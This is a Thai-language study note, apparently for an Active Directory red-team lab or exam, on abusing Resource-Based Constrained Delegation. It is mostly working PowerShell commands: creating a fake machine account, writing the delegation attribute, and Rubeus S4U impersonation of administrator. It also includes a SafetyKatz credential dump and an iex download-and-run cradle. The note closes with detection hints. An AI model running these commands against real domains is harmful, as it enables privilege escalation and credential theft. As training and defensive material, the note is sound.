 ## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Privilege Escalation** — ท่านี้พิเศษตรงที่บางครั้งใช้เป็น**จุดเริ่มต้นของการยึด domain** เลยก็ได้ ไม่ใช่แค่ lateral movement เพราะเงื่อนไขที่ต้องมีมันหาได้ง่ายกว่าที่คิด
    
- เปรียบเทียบ: จำ Constrained Delegation ที่ **"ฝ่ายต้นทาง" (web server) เป็นคนบอกว่าตัวเองมีสิทธิ์ไปหาใคร** ใช่ไหมครับ? RBCD คือ**สลับด้านกันหมด** — คราวนี้ **"ฝ่ายปลายทาง" (เช่น File Server) เป็นคนกำหนดเองว่า "ใครบ้างที่ฉันยอมให้เข้ามาปลอมตัวแทนคนอื่นได้"**
    
    เหมือนเจ้าของบ้าน (target computer) เขียนรายชื่อ **"แขก VIP ที่อนุญาตให้พา ใครก็ได้ เข้าบ้านแทน"** ไว้เอง ติดไว้ที่หน้าประตูบ้านตัวเอง — ไม่ต้องรอให้ Domain Admin มาอนุมัติส่วนกลางเหมือน Constrained Delegation แบบเดิม
    

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: สิทธิ์ **`WriteProperty`** หรือ **`GenericWrite`** บน attribute `ms-DS-Allowed-To-Act-On-Behalf-Of-Other-Identity` ของ **computer object เป้าหมาย**
- [ ] ต้องมี **computer account เป็นของตัวเอง** ที่จะใช้ปลอมตัว (เช่น account ที่เราสร้างเองผ่าน `MachineAccountQuota`)
- [ ] เครื่องมือที่ต้องมี: PowerView, Rubeus

> 💡 **จุดที่ทำให้ RBCD อันตรายและฮิตมาก:** โดย default ของ AD ทุกโดเมน **user ธรรมดาทุกคนมีสิทธิ์สร้าง computer account ได้เอง สูงสุด 10 เครื่อง** (ค่านี้เรียกว่า `MachineAccountQuota` หรือ `MAQ`) — พูดง่ายๆ คือ **user ธรรมดาที่ไม่มีสิทธิ์อะไรเลย ก็สามารถสร้าง "บัตรแขก" ของตัวเองขึ้นมาได้ฟรีๆ** แล้วใช้บัตรนั้นเป็นตัวปลอมในการโจมตี

## เครื่องมือ

- Powermad

## ⚔️ คำสั่งโจมตี (Attack Command)

```powershell
Find-InterestingDomainAcl -ResolveGUIDs | ?{($_.IdentityReferenceName -match "studentx") -and ($_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty|WriteDacl|WriteOwner")}
```

**ขั้นที่ 1: สร้าง computer account ของตัวเอง (ถ้ายังไม่มี)**

```powershell
# ใช้ Powermad
New-MachineAccount -MachineAccount FAKE01 -Password (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force)
```

**ขั้นที่ 2: หา computer object เป้าหมายที่เรามีสิทธิ์เขียน attribute ได้**

```powershell
Get-DomainComputer -Identity TARGET-PC | Get-ObjectAcl -ResolveGUIDs | Where-Object {$_.ActiveDirectoryRights -match "WriteProperty|GenericWrite"}
```

**ขั้นที่ 3: เขียน SID ของ FAKE01 ลงใน attribute ของเครื่องเป้าหมาย (ตั้งค่าว่า "ฉันอนุญาตให้ FAKE01 ปลอมตัวแทนใครก็ได้เข้ามาหาฉัน")**

```powershell
$FAKE01_SID = Get-DomainComputer FAKE01 -Properties objectsid | Select -Expand objectsid
```
หรือ ไม่ต้องใช้ Powerview
```powershell
$FAKE01SID = ([System.Security.Principal.NTAccount]"dcorp\FAKE01$").Translate([System.Security.Principal.SecurityIdentifier]).Value
```

```powershell
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$FAKE01_SID)"

$SDBytes = New-Object byte[] ($SD.BinaryLength)

$SD.GetBinaryForm($SDBytes, 0)

Get-DomainComputer TARGET-PC | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```

**ขั้นที่ 4: ใช้ Rubeus ทำ S4U (เหมือน Constrained Delegation แต่ใช้ credential ของ FAKE01 แทน)**

```powershell
C:\AD\Tools\Loader.exe -Path C:\AD\Tools\SafetyKatz.exe -args "sekurlsa::evasive-logonpasswords" "exit" > C:\AD\Tools\keys.txt
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args s4u /user:dcorp-std668$ /rc4:2668a14008a72bc3eca80866ab74fe12148949cfa17067cf46192764adafa416 /msdsspn:http/dcorp-mgmt /impersonateuser:administrator /ptt
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args s4u /user:dcorp-std668$ /rc4:<NTLM_HASH> /msdsspn:http/dcorp-mgmt /impersonateuser:administrator /ptt
```

# หรือ

```powershell
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.68/PowerView.ps1')
```

**บรรทัดที่ 2**

```powershell
Set-DomainRBCD -Identity dcorp-mgmt -DelegateFrom 'dcorp-std668$' -Verbose
```

**บรรทัดที่ 3**

```powershell
Get-DomainRBCD
```

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ตั๋วที่บอกว่า **"Administrator ต้องการเข้าถึง TARGET-PC"** — ปลอมโดย account `FAKE01$` ที่เราสร้างขึ้นเองแท้ๆ
- เข้าถึง TARGET-PC ด้วยสิทธิ์ระดับ Administrator ทันที (เช่น เข้า C$ share, รันคำสั่งผ่าน PsExec)

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- เข้าถึง TARGET-PC แล้ว → ถ้าเครื่องนี้เป็น **DC** → dump hash ต่อได้เลย หรือทำ **[[DCSync]]**
- ถ้าไม่ใช่ DC → ใช้เป็นฐานขยับไปเครื่องอื่นต่อ (lateral movement) หรือหา credential ที่ cache ไว้ในเครื่องนี้

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- การสร้าง computer account ใหม่ทันที (Event ID 4741) จาก user ที่ไม่ใช่ IT admin เป็นสัญญาณน่าสงสัย
- การแก้ไข attribute `msDS-AllowedToActOnBehalfOfOtherIdentity` เป็น event ที่เกิดไม่บ่อยในสภาพแวดล้อมปกติ ถ้า SIEM จับ event นี้ไว้จะเห็นทันที

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **คำถามฮิตที่สุดในหมวดนี้:** "ทำไม RBCD ถึงอันตรายกว่า Constrained Delegation แบบเดิม?" → เพราะ Constrained Delegation ต้องให้ **Domain Admin เป็นคนตั้งค่า** (`msDS-AllowedToDelegateTo`) แต่ RBCD attribute (`msDS-AllowedToActOnBehalfOfOtherIdentity`) **เจ้าของ computer object เองก็แก้ไขได้** ถ้ามีสิทธิ์ `GenericWrite`/`WriteProperty` — เปิดช่องให้ privilege escalation ได้ง่ายกว่ามาก
- **จุดที่ต้องเช็คก่อนเสมอ:** `MachineAccountQuota` ของโดเมนคือเท่าไหร่ (default = 10) — เช็คด้วย:
    
    ```powershell
    Get-DomainObject -Identity "DC=corp,DC=local" -Properties ms-DS-MachineAccountQuota
    ```
    
    ถ้า MAQ ถูกตั้งเป็น 0 (บาง org ปิดไว้เพื่อความปลอดภัย) → ต้องหา computer account ที่เรามี credential อยู่แล้วแทน จะสร้างใหม่ไม่ได้
- ต้องแยกให้ออกจาก Constrained Delegation ตรงจุดสำคัญ: **Constrained = ฝ่ายต้นทางกำหนดปลายทาง / RBCD = ฝ่ายปลายทางกำหนดต้นทาง** (ข้อสอบชอบเอาสองอันนี้มาสลับคำถามกันบ่อยมาก)

---

**ภาพรวม attack chain อัพเดตล่าสุด (ครบทั้ง 3 เทคนิค delegation):**

```
                    ┌─────────────────────────────┐
                    │  User ธรรมดา (ไม่มีสิทธิ์อะไรเลย)  │
                    └──────────────┬────────────────┘
                                   │ (มี MachineAccountQuota + WriteProperty)
                                   ▼
                        สร้าง Fake Computer Account
                                   │
                                   ▼
                    เขียนตัวเองลง msDS-AllowedToActOnBehalfOf...
                         ของเครื่องเป้าหมาย (RBCD)
                                   │
                                   ▼
                    S4U2Self + S4U2Proxy (ปลอมเป็น Admin)
                                   │
                                   ▼
                         เข้าถึงเครื่องเป้าหมายด้วยสิทธิ์สูง
                                   │
                          (ถ้าเป็น DC) ──> DCSync ──> Golden Ticket
```

ตอนนี้เราเรียนครบ 3 ท่า Delegation แล้วครับ (Unconstrained, Constrained, RBCD) — เห็นความต่างชัดขึ้นไหมครับ?

อยากไปต่อเรื่องไหนครับ? ตัวเลือกที่เกี่ยวข้องกันต่อเนื่องได้แก่ **Kerberoasting / AS-REP Roasting** (เจาะจากมุม weak password แทน) หรือ **ACL Abuse** (สิทธิ์ `GenericWrite`/`WriteProperty` ที่เราใช้ใน RBCD นี่แหละ มีท่าโจมตีอื่นต่อยอดได้อีกเพียบ)